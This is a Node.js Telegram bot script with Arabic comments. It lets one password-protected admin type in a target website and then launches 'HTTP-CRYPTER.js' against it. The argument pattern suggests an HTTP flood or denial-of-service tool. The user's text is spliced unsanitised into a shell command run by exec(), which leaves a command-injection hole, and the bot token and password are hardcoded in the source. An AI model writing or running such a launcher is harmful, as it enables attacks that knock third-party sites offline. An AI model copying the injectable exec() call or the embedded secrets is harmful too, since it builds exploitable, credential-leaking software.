const TelegramBot = require('node-telegram-bot-api');
const { exec } = require('child_process');

const TOKEN = '7813302624:AAFPSHI1NbKip6_is6WAW5YQnGHXBkEUp6E';
const ADMIN_ID = 6371768226; // الايدي الخاص بك
const PASSWORD = '5140';

const bot = new TelegramBot(TOKEN, { polling: true });

// لتخزين PID للأمر الجاري
let currentPID = null;

// لتخزين المستخدم الذي أدخل كلمة السر
let authorizedUsers = new Set();

// استقبال أي رسالة لتسجيل كلمة السر
bot.on('message', (msg) => {
    const chatId = msg.chat.id;

    // السماح فقط للادمن
    if (chatId != ADMIN_ID) {
        bot.sendMessage(chatId, '🚫 هذا البوت محمي، أدخل كلمة السر:');
        return;
    }

    // التحقق من كلمة السر
    if (!authorizedUsers.has(chatId)) {
        if (msg.text === PASSWORD) {
            authorizedUsers.add(chatId);
            bot.sendMessage(chatId, '✅ تم قبولك لأنك عبد الودود من قبل i0lam2');
        } else {
            bot.sendMessage(chatId, '❌ كلمة السر خاطئة.');
        }
        return;
    }
});

// زر البداية
bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id;
    if (!authorizedUsers.has(chatId)) return; // منع غير المصرح لهم

    const opts = {
        reply_markup: {
            inline_keyboard: [
                [{ text: 'تشغيل الأمر مع الموقع', callback_data: 'run_command' }],
                [{ text: 'توقيف العملية', callback_data: 'stop_command' }]
            ]
        }
    };
    bot.sendMessage(chatId, 'اختر زر لتشغيل أو إيقاف الأمر:', opts);
});

// التعامل مع الضغط على الأزرار
bot.on('callback_query', (callbackQuery) => {
    const chatId = callbackQuery.message.chat.id;
    const data = callbackQuery.data;

    if (!authorizedUsers.has(chatId)) {
        bot.sendMessage(chatId, '🚫 أنت غير مصرح لك.');
        bot.answerCallbackQuery(callbackQuery.id);
        return;
    }

    if (data === 'run_command') {
        bot.sendMessage(chatId, '📍 اكتب الموقع الآن:');

        bot.once('message', (msg) => {
            if (msg.text) {
                const site = msg.text;

                // ضع هنا الأمر الذي تريد تشغيله مع (site) كمتغير
                let commandTemplate = 'node HTTP-CRYPTER.js (site) 30 8000 5 c.txt';

                const command = commandTemplate.replace('(site)', site);

                // تنفيذ الأمر
                const process = exec(command, { maxBuffer: 1024 * 500 }, (error, stdout, stderr) => {
                    if (error) {
                        bot.sendMessage(chatId, `❌ Error:\n${error.message}`);
                        return;
                    }
                    if (stderr) {
                        bot.sendMessage(chatId, `⚠️ Stderr:\n${stderr}`);
                        return;
                    }
                    bot.sendMessage(chatId, `✅ Output:\n${stdout}`);
                });

                currentPID = process.pid;
                bot.sendMessage(chatId, `✅ تم تشغيل الأمر، PID: ${currentPID}`);
            }
        });
    }

    if (data === 'stop_command') {
        if (currentPID) {
            try {
                process.kill(currentPID, 'SIGKILL');
                bot.sendMessage(chatId, `🛑 تم إيقاف العملية PID: ${currentPID}`);
                currentPID = null;
            } catch (err) {
                bot.sendMessage(chatId, `❌ لم أتمكن من إيقاف العملية: ${err.message}`);
            }
        } else {
            bot.sendMessage(chatId, '⚠️ لا توجد عملية شغالة حالياً.');
        }
    }

    bot.answerCallbackQuery(callbackQuery.id);
});